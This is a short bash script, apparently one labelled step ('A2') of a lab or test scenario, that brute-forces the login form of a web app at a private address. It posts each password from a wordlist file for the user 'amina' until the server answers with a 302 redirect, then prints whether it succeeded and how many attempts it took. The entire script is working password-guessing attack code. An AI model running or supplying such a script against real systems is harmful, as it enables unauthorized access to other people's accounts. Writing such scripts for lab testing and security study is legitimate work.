#!/usr/bin/env bash
# A2 against the app login form. Tries each password in /tmp/wl.txt until one is accepted.
# Prints: "<success yes|no> <attempts>". A login is accepted when the server replies 302 (redirect to the data page).
set -eu
target="${1:-10.10.20.10}"; user=amina; n=0
while IFS= read -r pw; do
  n=$((n+1))
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 10 \
         --data-urlencode "username=$user" --data-urlencode "password=$pw" "http://$target/login")
  [ "$code" = 302 ] && { echo "yes $n"; exit 0; }
done < /tmp/wl.txt
echo "no $n"
